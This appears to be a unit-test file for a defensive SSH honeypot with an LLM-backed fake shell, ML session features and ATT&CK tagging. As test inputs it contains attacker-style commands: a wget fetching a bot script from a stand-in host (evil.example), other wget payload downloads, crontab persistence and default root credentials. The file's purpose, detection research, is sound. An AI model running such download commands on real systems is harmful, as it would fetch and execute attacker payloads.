"""Core unit tests — run: python -m pytest tests/ -q"""
import json
import os
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from honeypot.schema import Session                      # noqa: E402
from honeypot.logger import SessionLogger               # noqa: E402
from honeypot.vfs import VirtualFS                      # noqa: E402
from honeypot.llm_shell import FakeShell                # noqa: E402
from ml.features import extract, FEATURE_COLS           # noqa: E402
from ml.attck import tag                                # noqa: E402


def test_schema_roundtrip(tmp_path):
    s = Session(src_ip="1.2.3.4", src_port=1234, service="ssh", label="recon")
    s.open(); s.add_cred("root", "toor"); s.add_command("whoami", 200.0); s.close()
    errs = Session.validate(s.to_dict())
    assert errs == [], errs
    lg = SessionLogger(str(tmp_path / "s.jsonl"))
    lg.write(s)
    back = lg.read_all()
    assert len(back) == 1 and back[0]["label"] == "recon"


def test_vfs():
    v = VirtualFS()
    assert v.pwd() == "/home/admin"
    assert "root:x:0:0" in v.cat("/etc/passwd")
    v.mkdir("loot"); assert v.is_dir("loot")
    v.cd("loot"); assert v.pwd() == "/home/admin/loot"
    v.touch("a.txt"); assert "a.txt" in v.ls()
    assert v.cd("/nonexistent").startswith("bash: cd:")


def test_shell_canned_and_exit():
    sh = FakeShell({"llm": {"enabled": False}})
    assert sh.run("whoami") == "admin"
    assert "admin" in sh.run("id")
    assert sh.run("exit") == "__EXIT__"
    assert "command not found" in sh.run("definitely_not_a_cmd")


def test_shell_download_capture():
    sh = FakeShell({"llm": {"enabled": False}})
    out = sh.run("wget http://evil.example/bot.sh")
    assert "saved" in out
    assert sh.payload_captured and sh.payload_captured[0]["url"].endswith("bot.sh")


def test_features_shape():
    s = {"service": "ssh", "duration_s": 10, "src_port": 5555,
         "credentials": [{"user": "root", "pass": "123456"}] * 20,
         "commands": [{"cmd": "wget http://x/b.sh"}],
         "keystroke": {"n_events": 1, "flight_ms_mean": 40, "flight_ms_std": 5,
                      "paste_ratio": 1.0},
         "uploads": [{"sha256": "a" * 64, "size": 100}]}
    f = extract(s)
    assert set(FEATURE_COLS) <= set(f)
    assert f["n_creds"] == 20 and f["n_download_cmds"] == 1 and f["n_uploads"] == 1


def test_attck_tags():
    s = {"credentials": [{"user": "a", "pass": "b"}] * 15,
         "commands": [{"cmd": "wget http://x/s.sh"}, {"cmd": "crontab -e"}]}
    tactics = tag(s)
    assert any("Credential" in t for t in tactics)
    assert any("Persistence" in t for t in tactics)
